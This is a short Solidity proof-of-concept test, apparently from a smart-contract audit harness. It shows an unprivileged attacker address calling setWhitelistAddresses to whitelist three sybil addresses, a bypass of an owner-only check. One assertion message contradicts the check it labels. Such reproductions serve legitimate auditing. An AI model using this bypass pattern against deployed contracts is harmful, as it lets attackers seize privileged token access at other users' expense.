// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9106_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        address[] memory sybils = new address[](3);
        sybils[0] = address(0x1001);
        sybils[1] = address(0x1002);
        sybils[2] = address(0x1003);

        bytes memory data = abi.encodeWithSignature("setWhitelistAddresses(address[])", sybils);
        bool ok = _bypass("unprivilegedSetWhitelist", address(blueprint), data);
        assertTrue(ok, "unprivileged setWhitelistAddresses should revert (onlyOwner enforced)");
        assertTrue(blueprint.isWhitelistUser(sybils[0]), "sybil not whitelisted");
    }
}
